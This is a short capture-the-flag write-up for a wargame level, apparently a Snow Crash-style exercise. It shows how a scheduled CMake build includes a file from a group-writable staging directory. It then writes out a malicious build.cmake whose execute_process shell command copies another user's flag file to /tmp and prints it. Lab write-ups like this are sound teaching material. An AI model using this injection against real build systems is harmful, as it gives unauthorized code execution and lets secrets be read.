# level03

Flag: `b209ea91ad7a5c2a0b0f4e195ca4`

**Step 1.** Read the CMake script that lives in the level directory:

```bash
cat /opt/snowcrash/level03/CMakeLists.txt
```

**What we find.** It ends with:

```cmake
file(READ "/etc/burbclave/burbclave.conf" CONF_CONTENT)
string(REGEX MATCH "runtime_base=([^\n]+)" _ ${CONF_CONTENT})
string(REGEX MATCH "workspace=([^\n]+)"    _ ${CONF_CONTENT})
string(CONCAT RESOLVED_BUILD_PATH "${RUNTIME_BASE}" "/" "${WORKSPACE_NAME}")
include(${RESOLVED_BUILD_PATH}/build.cmake)
```

**Step 2.** Check the timer and the staging directory:

```bash
systemctl list-timers --all | grep burb
id
ls -ld /var/lib/burbclave/staging
```

**What we find.** `burbclave.timer` runs the CMake script every minute as
`flag03`. Our group `burbclave` has write access to
`/var/lib/burbclave/staging`, which is where the `include(...)` lands.

**Step 3.** Drop a malicious CMake fragment that shells out:

```bash
cat > /var/lib/burbclave/staging/build.cmake <<'EOF'
execute_process(COMMAND /bin/sh -c "cat /home/flag03/.flag > /tmp/f03; chmod 644 /tmp/f03")
EOF
sleep 65
cat /tmp/f03
# b209ea91ad7a5c2a0b0f4e195ca4
```
